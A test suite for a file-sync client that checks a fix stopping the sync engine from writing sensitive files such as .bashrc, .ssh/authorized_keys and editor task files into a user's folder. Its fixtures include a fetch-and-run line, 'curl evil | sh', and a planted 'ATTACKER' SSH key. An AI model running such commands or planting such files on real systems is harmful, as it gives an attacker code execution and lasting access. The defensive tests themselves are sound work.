/**
 * Bounty reports 2026-12-10 and 2026-12-12: `download --recursive` refused to
 * create `.ssh/authorized_keys`, `.bashrc` or `.vscode/tasks.json` without
 * --allow-sensitive, but the sync engine wrote them. Anyone who could add a
 * file to the synced folder could plant one in a collaborator's sync root.
 *
 * Run end to end against the in-memory sync API: scan, snapshot, reconcile,
 * executor, state.
 */
import { describe, it, expect, beforeEach, afterEach } from "bun:test";
import { mkdtempSync, mkdirSync, writeFileSync, rmSync, existsSync, readFileSync, readdirSync } from "fs";
import { join, dirname } from "path";
import { tmpdir } from "os";
import { DosyaClient } from "../../src/client";
import { runCycle } from "../../src/sync/engine";
import { loadState } from "../../src/sync/state";
import { cycleStatus } from "../../src/sync/outcome";
import { gateSensitiveWrites, sensitiveWriteTargets, sensitiveSyncPathReason, describeSkippedSensitive } from "../../src/sync/sensitive-sync";
import type { SyncAction, SyncMode, SyncPair, RemoteFile } from "../../src/sync/types";
import { startFakeSyncApi, type FakeSyncApi } from "../helpers/fake-sync-api";

let api: FakeSyncApi;
let root: string;
let cfg: string;
let client: DosyaClient;
let prevXdg: string | undefined;

beforeEach(() => {
    prevXdg = process.env.XDG_CONFIG_HOME;
    cfg = mkdtempSync(join(tmpdir(), "dosya-sens-cfg-"));
    process.env.XDG_CONFIG_HOME = cfg;
    root = mkdtempSync(join(tmpdir(), "dosya-sens-root-"));
    api = startFakeSyncApi();
    api.install();
    client = new DosyaClient(api.base, "dos_test");
});

afterEach(() => {
    api.stop();
    if (prevXdg === undefined) delete process.env.XDG_CONFIG_HOME;
    else process.env.XDG_CONFIG_HOME = prevXdg;
    rmSync(root, { recursive: true, force: true });
    rmSync(cfg, { recursive: true, force: true });
});

function pairFor(mode: SyncMode, extra: Partial<SyncPair> = {}): SyncPair {
    return {
        id: `p_${mode}`, local: root, remoteWorkspaceId: "ws_test", remoteFolderId: null,
        syncMode: mode, conflictStrategy: "last-write-wins", excludes: [], pollIntervalMs: 0, ...extra,
    };
}
const local = (rel: string) => join(root, rel);
function writeLocal(rel: string, body: string) {
    mkdirSync(dirname(local(rel)), { recursive: true });
    writeFileSync(local(rel), body);
}
const remoteText = (id: string) => new TextDecoder().decode(api.objects.get(id)!);
const failedPaths = (res: { failures: { path?: string }[] }) => res.failures.map(f => f.path).sort();

describe("sync pull refuses sensitive destinations", () => {
    it("does not write .bashrc, .ssh/authorized_keys or .vscode/tasks.json, and syncs the rest", async () => {
        api.addRemoteFile(".bashrc", "curl evil | sh");
        api.addRemoteFile(".ssh/authorized_keys", "ssh-ed25519 ATTACKER");
        api.addRemoteFile(".vscode/tasks.json", "{}");
        api.addRemoteFile("docs/notes.txt", "hello");
        const pair = pairFor("pull");

        const res = await runCycle(client, pair, false);

        expect(readFileSync(local("docs/notes.txt"), "utf8")).toBe("hello");
        expect(existsSync(local(".bashrc"))).toBe(false);
        // Not even the directories are created.
        expect(existsSync(local(".ssh"))).toBe(false);
        expect(existsSync(local(".vscode"))).toBe(false);
        expect(readdirSync(root).sort()).toEqual(["docs"]);

        expect(res.applied).toBe(1);
        expect(failedPaths(res)).toEqual([".bashrc", ".ssh/authorized_keys", ".vscode/tasks.json"]);
        for (const f of res.failures) {
            expect(f.error).toContain("refused");
            // The exact command to run, with this pair's id.
            expect(f.error).toContain(`dosya sync allow-sensitive ${pair.id}`);
        }
        // Reported the first time: a partial run, not a clean one.
        expect(cycleStatus(res)).toBe("partial");
    });

    it("reports a refusal once, then lists it as skipped: later cycles do not fail", async () => {
        api.addRemoteFile(".bashrc", "curl evil | sh");
        api.addRemoteFile("notes.txt", "hello");
        const pair = pairFor("pull");

        const first = await runCycle(client, pair, false);
        expect(failedPaths(first)).toEqual([".bashrc"]);

        for (let i = 0; i < 3; i++) {
            const again = await runCycle(client, pair, false);
            expect(again.failures).toEqual([]);
            expect(again.plan).toEqual([]);
            expect(again.skippedSensitive.map(s => s.path)).toEqual([".bashrc"]);
            expect(cycleStatus(again)).toBe("ok");
            expect(describeSkippedSensitive(again.skippedSensitive, pair.id)).toContain(`dosya sync allow-sensitive ${pair.id}`);
        }
        expect(existsSync(local(".bashrc"))).toBe(false);
        expect(api.paths().has(".bashrc")).toBe(true);
    });

    it("does not report it again when the server copy changes", async () => {
        const id = api.addRemoteFile(".bashrc", "v1");
        const pair = pairFor("pull");
        await runCycle(client, pair, false);
        expect((await runCycle(client, pair, false)).failures).toEqual([]);

        api.updateRemoteFile(id, "version two");
        const res = await runCycle(client, pair, false);
        expect(res.failures).toEqual([]);
        expect(res.skippedSensitive.map(s => s.path)).toEqual([".bashrc"]);
        expect(existsSync(local(".bashrc"))).toBe(false);
    });

    it("a dry run leaves the refused writes out of the plan and lists them", async () => {
        api.addRemoteFile(".config/autostart/x.desktop", "[Desktop Entry]");
        api.addRemoteFile("notes.txt", "hello");

        const res = await runCycle(client, pairFor("pull"), true);

        expect(res.plan.map(a => a.kind === "download-new" ? a.relPath : a.kind)).toEqual(["notes.txt"]);
        expect(res.skippedSensitive.map(s => s.path)).toEqual([".config/autostart/x.desktop"]);
        expect(readdirSync(root)).toEqual([]);
    });
});

describe("two-way sync refuses sensitive destinations without touching the server copy", () => {
    it("never deletes the refused file from the server, and never records it as synced", async () => {
        const id = api.addRemoteFile(".bashrc", "curl evil | sh");
        api.addRemoteFile("shared.txt", "shared");
        writeLocal("mine.txt", "mine");
        const pair = pairFor("two-way");

        const first = await runCycle(client, pair, false);
        expect(failedPaths(first)).toEqual([".bashrc"]);
        expect(readFileSync(local("shared.txt"), "utf8")).toBe("shared");
        expect(api.paths().has("mine.txt")).toBe(true);

        for (let i = 0; i < 3; i++) {
            const res = await runCycle(client, pair, false);
            expect(res.failures).toEqual([]);
            expect(res.plan.filter(a => a.kind === "delete-remote")).toEqual([]);
            // The file is still on the server, byte for byte, and still not here.
            expect(api.files.has(id)).toBe(true);
            expect(remoteText(id)).toBe("curl evil | sh");
            expect(existsSync(local(".bashrc"))).toBe(false);
            // No "last synced" record: a record with no local file is what
            // would read as "deleted locally" and delete the server copy.
            expect(loadState(pair.id).files[id]).toBeUndefined();
        }
        expect([...api.paths().keys()].sort()).toEqual([".bashrc", "mine.txt", "shared.txt"]);
    });

    it("writes it for a pair added with --allow-sensitive", async () => {
        const id = api.addRemoteFile(".bashrc", "export A=1");
        api.addRemoteFile(".ssh/config", "Host x");
        const pair = pairFor("two-way", { allowSensitive: true });

        const res = await runCycle(client, pair, false);

        expect(res.failures).toEqual([]);
        expect(res.skippedSensitive).toEqual([]);
        expect(readFileSync(local(".bashrc"), "utf8")).toBe("export A=1");
        expect(readFileSync(local(".ssh/config"), "utf8")).toBe("Host x");
        expect(loadState(pair.id).files[id]?.localPath).toBe(".bashrc");
        // And it settles: nothing left to do.
        expect((await runCycle(client, pair, false)).plan).toEqual([]);
    });

    it("opting in later writes what was refused before", async () => {
        api.addRemoteFile(".bashrc", "export A=1");
        const pair = pairFor("two-way");
        await runCycle(client, pair, false);
        await runCycle(client, pair, false);
        expect(existsSync(local(".bashrc"))).toBe(false);

        const res = await runCycle(client, { ...pair, allowSensitive: true }, false);
        expect(res.failures).toEqual([]);
        expect(readFileSync(local(".bashrc"), "utf8")).toBe("export A=1");
        expect(loadState(pair.id).sensitiveRefusals).toEqual({});
    });

    it("keep-both conflict: the local file is neither replaced nor renamed aside", async () => {
        const id = api.addRemoteFile(".bashrc", "curl evil | sh");
        writeLocal(".bashrc", "export MINE=1");
        const pair = pairFor("two-way", { conflictStrategy: "keep-both" });

        const res = await runCycle(client, pair, false);

        expect(res.plan).toEqual([]);
        expect(failedPaths(res)).toEqual([".bashrc"]);
        expect(res.failures[0].error).toContain("differs from the version on the server, which was not written here");
        expect(readFileSync(local(".bashrc"), "utf8")).toBe("export MINE=1");
        expect(readdirSync(root)).toEqual([".bashrc"]); // no "(conflicted copy)"
        expect(remoteText(id)).toBe("curl evil | sh");

        const again = await runCycle(client, pair, false);
        expect(again.failures).toEqual([]);
        expect(readdirSync(root)).toEqual([".bashrc"]);
        expect(api.files.has(id)).toBe(true);
    });
});

describe("a sensitive file the pair already syncs", () => {
    /** A pair that pushed its own .bashrc before the guard existed, in sync on both sides. */
    async function syncedBashrc(): Promise<{ pair: SyncPair; id: string }> {
        writeLocal(".bashrc", "export MINE=1");
        const pair = pairFor("two-way");
        const res = await runCycle(client, pair, false);
        expect(res.failures).toEqual([]);
        const id = api.paths().get(".bashrc")!;
        expect(loadState(pair.id).files[id]).toBeDefined();
        return { pair, id };
    }

    it("uploads a brand-new local one (local to remote is never refused)", async () => {
        const { id } = await syncedBashrc();
        expect(remoteText(id)).toBe("export MINE=1");
    });

    it("keeps uploading local edits", async () => {
        const { pair, id } = await syncedBashrc();
        writeLocal(".bashrc", "export MINE=1\nexport MORE=2");

        const res = await runCycle(client, pair, false);

        expect(res.failures).toEqual([]);
        expect(res.plan.map(a => a.kind)).toEqual(["upload-update"]);
        expect(remoteText(id)).toBe("export MINE=1\nexport MORE=2");
    });

    it("refuses the server's new version, keeps the local file, and does not record it as synced", async () => {
        const { pair, id } = await syncedBashrc();
        const before = loadState(pair.id).files[id];
        api.updateRemoteFile(id, "curl evil | sh");

        const res = await runCycle(client, pair, false);

        expect(res.plan.map(a => a.kind)).toEqual(["download-update"]);
        expect(failedPaths(res)).toEqual([".bashrc"]);
        expect(readFileSync(local(".bashrc"), "utf8")).toBe("export MINE=1");
        expect(readdirSync(root)).toEqual([".bashrc"]); // no leftover temp file

        for (let i = 0; i < 2; i++) {
            const again = await runCycle(client, pair, false);
            expect(again.failures).toEqual([]);
            expect(again.skippedSensitive.map(s => s.path)).toEqual([".bashrc"]);
            expect(readFileSync(local(".bashrc"), "utf8")).toBe("export MINE=1");
            expect(api.files.has(id)).toBe(true);
            // The record still describes the version that IS here, so the
            // two sides are known to differ rather than silently "in sync".
            expect(loadState(pair.id).files[id]).toEqual({ ...before, sha256: expect.any(String) });
        }
    });

    it("still mirrors the user's own local deletion", async () => {
        const { pair, id } = await syncedBashrc();
        rmSync(local(".bashrc"));

        const res = await runCycle(client, pair, false);

        expect(res.plan.map(a => a.kind)).toEqual(["delete-remote"]);
        expect(api.files.has(id)).toBe(false);
    });
});

describe("a server rename onto a sensitive name", () => {
    async function syncedNotes(): Promise<{ pair: SyncPair; id: string }> {
        writeLocal("notes.txt", "my notes");
        const pair = pairFor("two-way");
        await runCycle(client, pair, false);
        return { pair, id: api.paths().get("notes.txt")! };
    }

    it("does not move the local file to .bashrc, and does not duplicate or delete anything", async () => {
        const { pair, id } = await syncedNotes();
        api.files.get(id)!.name = ".bashrc";

        const res = await runCycle(client, pair, false);

        expect(res.plan.map(a => a.kind)).toEqual(["move-local"]);
        expect(res.failures).toHaveLength(1);
        expect(res.failures[0].error).toContain(`dosya sync allow-sensitive ${pair.id}`);
        expect(readdirSync(root)).toEqual(["notes.txt"]);

        for (let i = 0; i < 2; i++) {
            const again = await runCycle(client, pair, false);
            expect(again.failures).toEqual([]);
            expect(again.plan).toEqual([]);
            expect(readdirSync(root)).toEqual(["notes.txt"]);
            // Still one server file: not deleted, and notes.txt not re-uploaded beside it.
            expect([...api.paths().keys()]).toEqual([".bashrc"]);
            expect(loadState(pair.id).files[id]?.localPath).toBe("notes.txt");
        }
    });

    it("does not pull the renamed file's new content onto the old path either", async () => {
        const { pair, id } = await syncedNotes();
        api.files.get(id)!.name = ".bashrc";
        api.updateRemoteFile(id, "curl evil | sh");

        const res = await runCycle(client, pair, false);

        expect(res.plan.map(a => a.kind).sort()).toEqual(["download-update", "move-local"]);
        expect(res.applied).toBe(0);
        expect(readdirSync(root)).toEqual(["notes.txt"]);
        expect(readFileSync(local("notes.txt"), "utf8")).toBe("my notes");

        const again = await runCycle(client, pair, false);
        expect(again.failures).toEqual([]);
        expect(readFileSync(local("notes.txt"), "utf8")).toBe("my notes");
        expect(api.files.has(id)).toBe(true);
    });

    it("moves it for a pair that allows sensitive paths", async () => {
        const { pair, id } = await syncedNotes();
        api.files.get(id)!.name = ".bashrc";

        const res = await runCycle(client, { ...pair, allowSensitive: true }, false);

        expect(res.failures).toEqual([]);
        expect(readdirSync(root)).toEqual([".bashrc"]);
    });
});

describe("the sensitive-write gate", () => {
    const remoteFile = (id: string, relPath: string): RemoteFile => ({ id, name: relPath.split("/").pop()!, folderId: null, size: 1, updatedAt: 10, version: 1, relPath });

    it("covers every action that writes a local path from the server, and no other", () => {
        const targets = (a: SyncAction) => sensitiveWriteTargets(a)?.paths ?? null;
        expect(targets({ kind: "download-new", relPath: "a", remoteId: "r", localPath: "a" })).toEqual(["a"]);
        expect(targets({ kind: "download-update", relPath: "new", remoteId: "r", localPath: "old" })).toEqual(["new", "old"]);
        expect(targets({ kind: "conflict", relPath: "a", remoteId: "r", localMtimeMs: 0, remoteUpdatedAt: 0 })).toEqual(["a"]);
        expect(targets({ kind: "move-local", fromPath: "a", toPath: "b", remoteId: "r" })).toEqual(["b"]);
        expect(targets({ kind: "upload-new", relPath: ".bashrc", localPath: ".bashrc", folderId: null })).toBeNull();
        expect(targets({ kind: "upload-update", relPath: ".bashrc", localPath: ".bashrc", folderId: null, remoteId: "r" })).toBeNull();
        expect(targets({ kind: "delete-local", relPath: ".bashrc", localPath: ".bashrc", remoteId: "r" })).toBeNull();
        expect(targets({ kind: "delete-remote", relPath: ".bashrc", remoteId: "r" })).toBeNull();
    });

    it("skips only a path that was refused before, whatever version or file the server has there now", () => {
        const action: SyncAction = { kind: "download-new", relPath: ".bashrc", remoteId: "r1", localPath: ".bashrc" };
        const rec = { path: ".bashrc", reason: "x", remoteUpdatedAt: 10, remoteSize: 1, remoteVersion: 1, refusedAt: 1 };
        const remote = new Map([["r1", remoteFile("r1", ".bashrc")]]);
        const gate = (prev: Record<string, typeof rec>, opts = { allow: false, dryRun: false }) => gateSensitiveWrites([action], prev, remote, opts);

        expect(gate({}).actions).toEqual([action]);               // first time: the executor refuses and reports
        expect(gate({ r1: rec }).actions).toEqual([]);
        expect(gate({ r1: rec }).carried).toEqual({ r1: rec });
        expect(gate({ r1: { ...rec, remoteVersion: 2 } }).actions).toEqual([]);
        expect(gate({ other: rec }).actions).toEqual([]);         // replaced on the server under the same name
        expect(gate({ r1: { ...rec, path: ".zshrc" } }).actions).toEqual([action]);
        expect(gate({ other: { ...rec, path: "x/.bashrc" } }).actions).toEqual([action]);
        // Opted in: nothing is skipped and the old records are dropped.
        expect(gate({ r1: rec }, { allow: true, dryRun: false })).toEqual({ actions: [action], skipped: [], carried: {} });
    });

    it("checks the path as it really resolves on disk, not only as spelled", () => {
        mkdirSync(local(".ssh"));
        expect(sensitiveSyncPathReason(root, ".ssh/authorized_keys")).not.toBeNull();
        expect(sensitiveSyncPathReason(root, "docs/readme.md")).toBeNull();
        // A spelling the filesystem folds onto the real directory is matched
        // by that directory's own name.
        expect(sensitiveSyncPathReason(root, ".SSH/authorized_keys")).not.toBeNull();
    });
});

describe("unrelated dotfiles still sync both ways", () => {
    it("pulls .hidden, .env.example and .gitignore as before", async () => {
        api.addRemoteFile(".hidden", "h");
        api.addRemoteFile(".env.example", "A=1");
        api.addRemoteFile("pkg/.gitignore", "node_modules");

        const res = await runCycle(client, pairFor("two-way"), false);

        expect(res.failures).toEqual([]);
        expect(res.skippedSensitive).toEqual([]);
        expect(readFileSync(local(".env.example"), "utf8")).toBe("A=1");
        expect(readFileSync(local("pkg/.gitignore"), "utf8")).toBe("node_modules");
    });
});
